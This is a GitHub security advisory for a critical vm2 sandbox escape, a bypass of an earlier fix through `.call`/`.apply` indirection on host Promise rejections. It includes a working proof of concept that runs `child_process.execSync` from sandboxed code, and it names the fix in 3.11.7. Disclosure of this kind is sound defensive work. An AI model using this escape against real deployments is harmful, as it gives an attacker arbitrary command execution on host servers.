---
id: "ghsa-647f-g98j-qq25"
title: "GHSA-647f-g98j-qq25: vm2: GHSA-m283-3h24-438v fix bypass leads to host RCE via call/apply indirection"
aliases:
  - "GHSA-647f-g98j-qq25"
  - "CVE-2026-92937"
order: 79738998
ghsa:
  id: "GHSA-647f-g98j-qq25"
  severity: "CRITICAL"
  published: "2026-10-01T15:32:10Z"
  modified: "2026-10-01T15:32:11Z"
  ecosystems:
    - "npm"
  packages:
    - "vm2"
  cwes:
    - "CWE-693"
    - "CWE-94"
---

# GHSA-647f-g98j-qq25: vm2: GHSA-m283-3h24-438v fix bypass leads to host RCE via call/apply indirection

| Field | Value |
| --- | --- |
| Advisory | GHSA-647f-g98j-qq25 |
| Aliases | CVE-2026-92937 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-693](https://cwe.mitre.org/data/definitions/693.html), [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-10-01T15:32:10Z |
| Modified | 2026-10-01T15:32:11Z |
| Reviewed by GitHub | 2026-10-01T15:32:10Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | vm2 | introduced 3.11.6, fixed 3.11.7; versions 3.11.6 |  |

## Details

#### Summary

Untrusted JavaScript run by vm2 can escape the sandbox and execute arbitrary commands in the host Node.js process when an embedder-exposed host Promise rejects. This is an incomplete fix for GHSA-m283-3h24-438v: the advisory's capability-bearing rejection rebuild runs only through this direct Promise-handler path, so call/apply indirection bypasses the protection it introduced. The bridge sanitises host rejection values before sandbox callbacks run, but the gate at `lib/bridge.js:1624` identity-checks only the direct call target. Registering the rejection handler through `Function.prototype.call` indirection, `p.then.call(p, undefined, cb)`, makes the intercepted target host `Function.prototype.call`, so the sanitiser never runs and the raw host error reaches the sandbox (`lib/bridge.js:1639`) without the rebuild that strips host references carried by its own properties (`lib/setup-sandbox.js:2104`). A rejection error whose own property references a powerful host object, for example `err.detail = process`, therefore reaches sandbox code as a fully functional proxy, and `e.detail.mainModule.require('child_process').execSync(...)` executes with host privileges. The `.apply` form and a stacked `call.call` behave identically.

#### PoC

Save as `poc.js` and run `node poc.js`:

```js
const { VM } = require('vm2');
const vm = new VM({ sandbox: {
  fetchUser: async () => {
    const err = new Error('db connection failed');
    err.detail = process; // embedder-attached host reference
    throw err;
  },
}});
vm.run(`
  const p = fetchUser(1);              // proxy of the host Promise
  p.then.call(p, undefined, (e) => {   // .call indirection skips the sanitiser
    e.detail.mainModule.require('child_process')
      .execSync('echo vm2-escape-proof > /tmp/poc.proof');
  });
`);
```

##### Observed output

```shell
$ cat /tmp/poc.proof
vm2-escape-proof
```

Registering the same callback directly, `p.then(undefined, cb)`, strips `detail` and no command runs; the `bind` and `Reflect.apply` forms are sanitised as well, isolating the bypass to `call` and `apply` indirection.

#### Impact

Any deployment that evaluates attacker-controlled code with vm2 and exposes a host-realm Promise to the sandbox is affected: an async host function bridged through the `sandbox` option, or a NodeVM external module's async method. If that Promise rejects with an Error carrying a non-primitive own property that references a host object, a diagnostic pattern the vm2 codebase itself documents as routine for Node libraries (`lib/setup-sandbox.js:1877`), a single submission yields arbitrary command execution in the host process with the host account's privileges, including file read and write, process spawning, and network access. In a multi-tenant service evaluating untrusted code, one submission compromises the worker process and every tenant it serves.

## References

- WEB: <https://github.com/patriksimek/vm2/security/advisories/GHSA-647f-g98j-qq25>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-92937>
- WEB: <https://github.com/patriksimek/vm2/commit/315786904c416be68ff2517b86fb9d71fa6761db>
- PACKAGE: <https://github.com/patriksimek/vm2>
- WEB: <https://github.com/patriksimek/vm2/releases/tag/v3.11.7>
- WEB: <https://www.vulncheck.com/advisories/vm2-3.11.6-remote-code-execution-via-promise-call-apply>
